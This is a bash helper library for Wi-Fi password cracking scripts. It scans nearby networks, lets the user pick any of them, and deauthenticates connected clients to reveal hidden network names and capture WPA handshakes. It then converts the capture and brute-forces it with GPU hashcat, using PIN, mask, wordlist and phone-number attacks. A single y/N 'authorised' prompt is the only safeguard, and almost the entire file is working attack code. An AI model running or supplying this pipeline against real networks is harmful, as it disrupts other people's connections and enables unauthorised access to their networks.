#!/usr/bin/env bash
#
# lib.sh — shared stages for the local Wi-Fi recovery scripts.
# Sourced by air-recover.sh (deauth method) and hotspot.sh (evil-twin method).
# Not meant to be run on its own.
#
# FOR RECOVERING THE PASSWORD OF A NETWORK YOU OWN / ARE AUTHORISED TO TEST.
#
set -Eeuo pipefail

# ---- tunables (override via environment) ------------------------------------
IFACE="${IFACE:-wlp1s0}"                 # base wireless interface
OUT="${OUT:-$(cd "$(dirname "${BASH_SOURCE[1]:-$0}")" && pwd)}"  # output = the calling script's dir
LIST_NETWORKS="${LIST_NETWORKS:-15}"     # how many networks to list
SCAN_SECS="${SCAN_SECS:-5}"             # network-scan duration
CLIENT_SCAN_SECS="${CLIENT_SCAN_SECS:-5}" # client/station enumeration duration
CAP_ROUNDS="${CAP_ROUNDS:-10}"           # handshake-capture attempts
ROUND_SECS="${ROUND_SECS:-8}"            # seconds per capture round
REVEAL_SECS="${REVEAL_SECS:-30}"         # max seconds to spend de-cloaking a hidden ESSID
PWLEN_DEFAULT="${PWLEN_DEFAULT:-8}"      # default numeric password length

# pick the first wordlist that actually exists as the prompt's default; you can
# always type any other path at the prompt (or set WORDLIST_DEFAULT yourself).
_find_wordlist() {
    local c
    for c in /usr/share/wordlists/rockyou.txt /usr/share/seclists/Passwords/rockyou.txt \
             /usr/share/hashcat/wordlists/rockyou.txt "$HOME/rockyou.txt" \
             "$HOME/wordlists/rockyou.txt"; do
        [[ -r "$c" ]] && { printf '%s' "$c"; return; }
    done
    printf '%s' "/usr/share/wordlists/rockyou.txt"   # fallback shown in the prompt
}
WORDLIST_DEFAULT="${WORDLIST_DEFAULT:-$(_find_wordlist)}"

# expand a leading ~ to $HOME so pasted paths like ~/wordlists/x.txt work.
_expand_path() { local p="$1"; printf '%s' "${p/#\~/$HOME}"; }

# ---- shared state -----------------------------------------------------------
MON_IFACE="" ; DEAUTH_MON="" ; TMP="" ; SESSION="" ; PCAP="" ; HC22000=""
BSSID="" ; CHANNEL="" ; ESSID="" ; SAFE_ESSID="" ; CAP=""
CLIENT_COUNT=0
declare -a PIDS=() ; declare -a CLIENTS=()

log()  { printf '\n\033[1;36m[%s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*"; }
die()  { printf '\n\033[1;31mERROR:\033[0m %s\n' "$*" >&2; exit 1; }
ask()  { local a; read -rp $'\n'"$1"' [y/N] ' a; [[ "$a" =~ ^[Yy]$ ]]; }
# ask_ynp PROMPT — three-way prompt. Echoes 'y', 'n' or 'p' (pick another).
# Default y, so pressing Enter takes the [y] path without typing anything.
ask_ynp() { local a; read -rp $'\n'"$1"' [Y/n/p] ' a
            case "${a,,}" in n*) echo n ;; p*) echo p ;; *) echo y ;; esac; }

# ---- progress UI ------------------------------------------------------------
# countdown SECS [label] — tick SECS..1 down in real time, in place, so a wait
# never looks frozen. Honours a global STOP=1 (set by wireshark.sh on Ctrl+C).
countdown() {
    local secs="$1" label="${2:-waiting}" t
    # not a terminal (piped/logged)? skip the redraws, just wait quietly.
    if [ ! -t 1 ]; then log "$label (${secs}s)..."; sleep "$secs" || true; return 0; fi
    t="$secs"
    while [ "$t" -gt 0 ]; do
        [ "${STOP:-0}" = 1 ] && { printf '\r\033[K'; return 0; }
        printf '\r\033[1;36m  %s\033[0m \033[1m%2ds\033[0m ' "$label" "$t"
        sleep 1 || true
        t=$((t - 1))
    done
    printf '\r\033[K'
}

# spin PID [label] — wait for a background job of unknown duration (convert).
spin() {
    local pid="$1" label="${2:-working}" rc=0
    log "$label..."
    wait "$pid" 2>/dev/null || rc=$?
    return "$rc"
}

# kill our background jobs and restore the radio(s); wired to the caller's traps.
cleanup() {
    local p
    for p in "${PIDS[@]:-}"; do [[ -n "$p" ]] && sudo kill "$p" 2>/dev/null || true; done
    [[ -n "$TMP" ]] && rm -f "$TMP" "$TMP"-*.csv 2>/dev/null || true
    if [[ -n "$MON_IFACE" ]]; then
        log "Restoring wireless interface(s) to managed mode..."
        sudo airmon-ng stop "$MON_IFACE" >/dev/null 2>&1 || true
        [[ -n "$DEAUTH_MON" ]] && sudo airmon-ng stop "$DEAUTH_MON" >/dev/null 2>&1 || true
        sudo systemctl restart NetworkManager >/dev/null 2>&1 || true
    fi
}

need() { local c; for c in "$@"; do command -v "$c" >/dev/null || die "missing dependency: $c"; done; }

confirm_authorised() {
    log "This tool is for recovering YOUR OWN Wi-Fi password only."
    ask "Confirm you own / are authorised to test this network?" || die "aborted by user"
}

# start_monitor <base-iface> -> prints the monitor interface name
start_monitor() {
    local base="$1" mon
    sudo airmon-ng start "$base" >/dev/null
    if   [[ -e "/sys/class/net/${base}mon" ]]; then mon="${base}mon"
    elif [[ -e "/sys/class/net/${base}"    ]]; then mon="$base"
    else mon="$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -m1 mon || true)"; fi
    [[ -n "$mon" && -e "/sys/class/net/$mon" ]] || die "could not determine monitor interface for $base"
    printf '%s' "$mon"
}

# reveal_hidden <bssid> <channel> — try to de-cloak a hidden network's name.
# A hidden AP just omits its ESSID from beacons; the name is NOT encrypted and
# leaks in the clear whenever a client associates or probes. So we lock onto the
# BSSID+channel and send short deauths to nudge any connected device to
# reconnect, then read the ESSID airodump recovers from the reassociation.
# Sets REVEALED to the name on success (empty on failure). For YOUR network only.
REVEALED=""
reveal_hidden() {
    local bssid="$1" ch="$2" tmp csv name line t=0
    REVEALED=""
    log "De-cloaking hidden network $bssid (ch $ch) for up to ${REVEAL_SECS}s..."
    log "Reconnect a device to '$bssid' now (toggle its Wi-Fi) to speed this up."
    tmp="$(mktemp)"
    sudo airodump-ng --bssid "$bssid" --channel "$ch" \
        --output-format csv --write "$tmp" "$MON_IFACE" >/dev/null 2>&1 &
    local ad=$!
    csv="$tmp-01.csv"
    while [ "$t" -lt "$REVEAL_SECS" ]; do
        # a broadcast deauth knocks associated clients off so they re-probe,
        # carrying the real ESSID in the reassociation frames.
        sudo aireplay-ng --deauth 3 -a "$bssid" "$MON_IFACE" >/dev/null 2>&1 || true
        countdown 5 "Revealing hidden name"
        t=$((t + 5))
        [[ -s "$csv" ]] || continue
        name=""
        while IFS= read -r line; do
            [[ -n "$line" ]] && { name="$line"; break; }
        done < <(awk -F',' -v b="$bssid" '
            /Station MAC/ { exit }
            $1 ~ /^ *([0-9A-Fa-f]{2}:){5}/ {
                g=$1; gsub(/^ +| +$/,"",g)
                if (toupper(g)==toupper(b)) { e=$14; gsub(/^ +| +$/,"",e); print e }
            }' "$csv")
        if [[ -n "$name" ]]; then REVEALED="$name"; break; fi
    done
    sudo kill "$ad" 2>/dev/null || true
    wait "$ad" 2>/dev/null || true
    rm -f "$tmp" "$tmp"-*.csv 2>/dev/null || true
    if [[ -n "$REVEALED" ]]; then
        log "Revealed ESSID: '$REVEALED'"
    else
        log "Could not reveal the name — no client associated in time."
        log "The handshake attack still works by BSSID; only the evil-twin clone needs the name."
    fi
}

# scan with MON_IFACE, list the 10 strongest APs, let the user pick one.
# sets BSSID CHANNEL ESSID SAFE_ESSID SESSION CAP HC22000
scan_and_select() {
    local csv scan_pid i n pwr bssid ch essid sel
    # Scan/list loop: you can rescan as many times as you want — handy if you
    # don't like the 10 shown, or you move to a different spot for better signal.
    while :; do
        log "Scanning for ${SCAN_SECS}s..."
        rm -f "$TMP" "$TMP"-*.csv 2>/dev/null || true   # clear any previous rescan
        TMP="$(mktemp)"
        sudo timeout "$SCAN_SECS" airodump-ng \
            --output-format csv --write "$TMP" "$MON_IFACE" >/dev/null 2>&1 &
        scan_pid=$!
        countdown "$SCAN_SECS" "Scanning networks"
        wait "$scan_pid" 2>/dev/null || true
        csv="$TMP-01.csv"

        NETS=()
        [[ -s "$csv" ]] && mapfile -t NETS < <(awk -F',' '
            /Station MAC/ { exit }
            NF >= 14 && $1 ~ /^ *([0-9A-Fa-f]{2}:){5}/ {
                for (i=1;i<=14;i++) gsub(/^ +| +$/,"",$i)
                if ($4 ~ /^[0-9]+$/)
                    printf "%d\t%s\t%s\t%s\n", ($9==""?-99:$9), $1, $4, ($14==""?"<hidden>":$14)
            }' "$csv" | sort -t$'\t' -k1 -rn | head -n "$LIST_NETWORKS")

        if [[ "${#NETS[@]}" -eq 0 ]]; then
            log "No networks found this time."
        else
            printf '\n  %-3s %-18s %-4s %-6s %s\n' "#" "BSSID" "CH" "PWR" "ESSID"
            printf '  %s\n' "------------------------------------------------------------"
            i=1
            for n in "${NETS[@]}"; do
                IFS=$'\t' read -r pwr bssid ch essid <<< "$n"
                printf '  %-3s %-18s %-4s %-6s %s\n' "$i" "$bssid" "$ch" "$pwr" "$essid"
                ((i++)) || true
            done
        fi

        read -rp $'\nPick a network number, or [r] to rescan: ' sel
        if [[ "$sel" =~ ^[Rr]$ ]]; then
            log "Rescanning — move to a new spot now if you want different networks."
            continue
        fi
        if [[ "$sel" =~ ^[0-9]+$ && "$sel" -ge 1 && "$sel" -le "${#NETS[@]}" ]]; then
            break
        fi
        log "Not a valid choice — type a number from the list, or 'r' to rescan."
    done
    IFS=$'\t' read -r _ BSSID CHANNEL ESSID <<< "${NETS[$((sel-1))]}"
    log "Target: $ESSID  ($BSSID, ch $CHANNEL)"

    # Hidden network? Offer to de-cloak the name before going further.
    if [[ "$ESSID" == "<hidden>" ]]; then
        if ask "'$BSSID' is hidden. Try to reveal its real name first?"; then
            reveal_hidden "$BSSID" "$CHANNEL"
            [[ -n "$REVEALED" ]] && ESSID="$REVEALED"
        fi
    fi

    SAFE_ESSID="$(tr -cd '[:alnum:]_.-' <<< "$ESSID")"; SAFE_ESSID="${SAFE_ESSID:-target}"
    SESSION="$OUT"
    CAP="$SESSION/${SAFE_ESSID}_handshake"
    HC22000="$SESSION/${SAFE_ESSID}_handshake.hc22000"
    rm -f "$CAP"-*.cap "$HC22000" 2>/dev/null || true   # clear stale files for this ESSID
}

# count_clients — short targeted scan that enumerates the stations currently
# associated with the chosen AP, so you know whether a deauth has anything to
# kick before you spend rounds on it.
# Populates CLIENTS (station MACs) and CLIENT_COUNT.
count_clients() {
    local secs="${1:-$CLIENT_SCAN_SECS}" tmp csv
    log "Counting devices connected to '$ESSID' ($BSSID, ch $CHANNEL) over ${secs}s..."
    tmp="$(mktemp)"
    sudo timeout "$secs" airodump-ng --bssid "$BSSID" --channel "$CHANNEL" \
        --output-format csv --write "$tmp" "$MON_IFACE" >/dev/null 2>&1 &
    local cc_pid=$!
    countdown "$secs" "Counting devices"
    wait "$cc_pid" 2>/dev/null || true
    csv="$tmp-01.csv"
    CLIENTS=() ; CLIENT_COUNT=0
    if [[ -s "$csv" ]]; then
        mapfile -t CLIENTS < <(awk -F',' -v bssid="$BSSID" '
            f && NF >= 6 {
                gsub(/^ +| +$/,"",$1); gsub(/^ +| +$/,"",$6)
                if (toupper($6) == toupper(bssid) && $1 ~ /^([0-9A-Fa-f]{2}:){5}/)
                    print $1
            }
            /Station MAC/ { f = 1 }
        ' "$csv")
    fi
    rm -f "$tmp" "$tmp"-*.csv 2>/dev/null || true
    CLIENT_COUNT="${#CLIENTS[@]}"

    if [[ "$CLIENT_COUNT" -eq 0 ]]; then
        log "No connected devices seen on '$ESSID' in ${secs}s."
        log "A deauth can only force a handshake when a device is connected — with"
        log "zero clients the capture rounds will almost certainly find nothing."
    else
        log "$CLIENT_COUNT device(s) connected to '$ESSID' ($BSSID):"
        local c; for c in "${CLIENTS[@]}"; do printf '      \033[1;33m- %s\033[0m\n' "$c"; done
    fi
}

# have_handshake <capfile> -> 0 if it holds usable EAPOL/PMKID for cracking.
# Uses hcxpcapngtool so it also detects evil-twin M1+M2 half-handshakes.
have_handshake() {
    local cap="$1" t; [[ -s "$cap" ]] || return 1
    t="$(mktemp)"
    hcxpcapngtool -o "$t" "$cap" >/dev/null 2>&1 || true
    local ok=1; [[ -s "$t" ]] && ok=0
    rm -f "$t"; return "$ok"
}

# gate 1 — ask before converting PCAP to HC22000. returns non-zero if declined.
convert_gate() {
    ask "Convert the capture to hashcat .hc22000 format?" || { log "Stopping. Capture kept at: $PCAP"; return 1; }
    hcxpcapngtool -o "$HC22000" "$PCAP" >/dev/null 2>&1 &
    spin $! "Converting capture" || true
    [[ -s "$HC22000" ]] || die "conversion produced no usable hash (handshake may be incomplete)"
    log "Wrote: $HC22000"
    rm -f "$CAP"-*.cap "$PCAP" 2>/dev/null || true   # drop the raw capture, keep only the .hc22000
    log "Removed raw capture; keeping $HC22000"
}

# ---- GPU / backend selection ------------------------------------------------
# List every compute device hashcat can see (GPUs and CPUs), recommend the
# strongest GPU, and let the user choose one before any cracking. The choice is
# remembered so every hashcat run this session is pinned to it. Falls back to
# hashcat's own default when no device is found. Runs once per session.
declare -a HASHCAT_DEV=()
HASHCAT_DEV_DONE=0
pick_gpu() {
    (( HASHCAT_DEV_DONE )) && return 0
    HASHCAT_DEV_DONE=1

    # AMD/Intel integrated GPUs talk through Mesa's Rusticl OpenCL driver, which
    # stays dormant until RUSTICL_ENABLE names a backend. If the Rusticl ICD is
    # installed (pkg: opencl-mesa) and nothing set it already, switch it on for
    # radeonsi (AMD) and iris (Intel) so BOTH the probe below and the crack can
    # see the iGPU. Exported, so every later hashcat run inherits it. No-op when
    # Rusticl isn't installed.
    if [[ -z "${RUSTICL_ENABLE:-}" ]] && compgen -G "/etc/OpenCL/vendors/rusticl*.icd" >/dev/null 2>&1; then
        export RUSTICL_ENABLE="radeonsi,iris"
        log "Enabled Mesa Rusticl OpenCL (RUSTICL_ENABLE=$RUSTICL_ENABLE) for the integrated GPU."
    fi

    local info
    info="$(hashcat -I 2>/dev/null || true)"
    if [[ -z "$info" ]]; then
        log "hashcat found no usable backend — it will fall back to CPU."
        log "Install a GPU runtime for a speed-up: opencl-mesa (AMD/Intel iGPU, via Rusticl),"
        log "rocm-opencl-runtime (AMD discrete), or opencl-nvidia (NVIDIA)."
        return 0
    fi

    # Parse every "Backend Device ID #N" block into: id \t type \t CUs \t mem \t name.
    # CUDA/HIP devices omit the "Type" line but are always GPUs; OpenCL devices
    # carry an explicit Type (GPU or CPU). Emitting on every section / platform /
    # device boundary keeps platform-level "Name:" lines out of a device.
    local -a devs
    mapfile -t devs < <(awk '
        function emit(){ if (id!="") { t=type; if (t=="" && gpudef) t="GPU"; if (t=="") t="?"; printf "%s\t%s\t%s\t%s\t%s\n", id, t, proc, mem, name } id="" }
        /^CUDA Info/    { emit(); gpudef=1; next }
        /^HIP Info/     { emit(); gpudef=1; next }
        /^OpenCL Info/  { emit(); gpudef=0; next }
        /Platform ID #/ { emit(); next }
        /Backend Device ID #/ { emit(); id=$NF; sub(/#/,"",id); type=""; name=""; proc=0; mem=0; next }
        id!="" && /^[[:space:]]*Type[. ]*:/            { type=$NF }
        id!="" && /^[[:space:]]*Name[. ]*:/            { v=$0; sub(/^[^:]*:[[:space:]]*/,"",v); name=v }
        id!="" && /^[[:space:]]*Processor\(s\)[. ]*:/  { v=$0; sub(/^[^:]*:[[:space:]]*/,"",v); sub(/[[:space:]].*/,"",v); proc=v }
        id!="" && /^[[:space:]]*Memory\.Total[. ]*:/   { v=$0; sub(/^[^:]*:[[:space:]]*/,"",v); sub(/[[:space:]].*/,"",v); mem=v }
        END { emit() }
    ' <<< "$info")

    if [[ "${#devs[@]}" -eq 0 ]]; then
        log "No compute devices reported — letting hashcat choose its default."
        return 0
    fi

    # Split the parsed lines into parallel arrays and find the recommended device:
    # the GPU with the most compute units (tie-break: most memory).
    local -a d_id d_type d_proc d_mem d_name
    local line rec=-1 rec_proc=-1 rec_mem=-1 i=0
    for line in "${devs[@]}"; do
        local did dtype dproc dmem dname
        IFS=$'\t' read -r did dtype dproc dmem dname <<< "$line"
        d_id+=("$did"); d_type+=("$dtype"); d_proc+=("$dproc"); d_mem+=("$dmem"); d_name+=("$dname")
        if [[ "$dtype" == "GPU" ]] && { (( dproc > rec_proc )) || { (( dproc == rec_proc )) && (( dmem > rec_mem )); }; }; then
            rec="$i"; rec_proc="$dproc"; rec_mem="$dmem"
        fi
        i=$((i + 1))
    done

    # Show the menu.
    printf '\n  Compute devices hashcat can use:\n'
    printf '  %-3s %-3s %-5s %-6s %-9s %s\n' "#" "id" "type" "CUs" "mem(MB)" "name"
    printf '  %s\n' "----------------------------------------------------------------"
    for ((i = 0; i < ${#d_id[@]}; i++)); do
        local mark="  "
        [[ "$i" -eq "$rec" ]] && mark=" *"
        printf '  %-3s %-3s %-5s %-6s %-9s %s%s\n' \
            "$((i + 1))" "${d_id[i]}" "${d_type[i]}" "${d_proc[i]}" "${d_mem[i]}" "${d_name[i]}" "$mark"
    done
    [[ "$rec" -ge 0 ]] && printf '\n  * = recommended (strongest GPU)\n'

    # Default to the recommended GPU, else the first device. Non-interactive
    # (piped) sessions just take the default without prompting.
    local default_n sel
    if [[ "$rec" -ge 0 ]]; then default_n=$((rec + 1)); else default_n=1; fi
    if [ -t 0 ]; then
        read -rp $'\n  Device number to use ['"$default_n"']: ' sel
    else
        sel=""
    fi
    sel="${sel:-$default_n}"
    if ! [[ "$sel" =~ ^[0-9]+$ && "$sel" -ge 1 && "$sel" -le "${#d_id[@]}" ]]; then
        log "Not a valid choice — using the recommended device (#$default_n)."
        sel="$default_n"
    fi
    local idx=$((sel - 1))

    # -d pins the exact device; -D matches its type (1 CPU, 2 GPU) so hashcat
    # actually enables it; -w 3 = high workload profile.
    local dtflag=2
    [[ "${d_type[idx]}" == "CPU" ]] && dtflag=1
    HASHCAT_DEV=(-d "${d_id[idx]}" -D "$dtflag" -w 3)
    log "Using device #${d_id[idx]} — ${d_name[idx]} (${d_type[idx]}, ${d_proc[idx]} CU, ${d_mem[idx]} MB)."
}

_run_hashcat() {
    pick_gpu
    log "Running: hashcat -m 22000 ${HASHCAT_DEV[*]} $*"
    hashcat -m 22000 "${HASHCAT_DEV[@]}" "$@" --status || true
}

# gate 2 — ask before cracking, then offer an attack strategy.
crack_gate() {
    ask "Brute-force the hash now with hashcat?" || { log "Stopping. Hash kept at: $HC22000"; return 0; }

    cat <<EOF

  Attack strategy:
    1) Numeric PIN       - all digits, length you choose (default $PWLEN_DEFAULT)
    2) Custom mask       - pin the parts you remember, e.g. 2024?d?d?d?d
                           tokens: ?d digit  ?l lower  ?u upper  ?s symbol  ?a any
    3) Wordlist + rules  - e.g. rockyou.txt, with an optional hashcat rule file
    4) Phone number mask - runs a phone-number .hcmask file
                           (default: wordlists/uz-phone.hcmask)
EOF
    local choice; read -rp "  Choose [1]: " choice; choice="${choice:-1}"
    case "$choice" in
        1)  local len; read -rp "  Digits [$PWLEN_DEFAULT]: " len
            [[ "$len" =~ ^[0-9]+$ ]] || len="$PWLEN_DEFAULT"
            _run_hashcat -a 3 "$HC22000" "$(printf '?d%.0s' $(seq 1 "$len"))" ;;
        2)  local mask; read -rp "  Mask: " mask
            [[ -n "$mask" ]] || die "empty mask"
            _run_hashcat -a 3 "$HC22000" "$mask" ;;
        3)  local wl rule
            while :; do
                read -rp "  Wordlist path [$WORDLIST_DEFAULT]: " wl; wl="${wl:-$WORDLIST_DEFAULT}"
                wl="$(_expand_path "$wl")"
                [[ -r "$wl" ]] && break
                printf '  not readable: %s — type another path.\n' "$wl"
            done
            read -rp "  Rule file (blank = none): " rule; rule="$(_expand_path "$rule")"
            if [[ -n "$rule" ]]; then
                [[ -r "$rule" ]] || die "rule file not readable: $rule"
                _run_hashcat -a 0 "$HC22000" "$wl" -r "$rule"
            else
                _run_hashcat -a 0 "$HC22000" "$wl"
            fi ;;
        4)  local mask_file="${UZ_PHONE_MASK:-$OUT/wordlists/uz-phone.hcmask}"
            [[ -r "$mask_file" ]] || die "phone mask file not found: $mask_file"
            log "Phone-number mask sweep: $mask_file (10 million candidates per mask line)."
            _run_hashcat -a 3 "$HC22000" "$mask_file" ;;
        *)  die "invalid choice" ;;
    esac

    log "Recovered password(s):"
    hashcat -m 22000 "$HC22000" --show 2>/dev/null || true
}
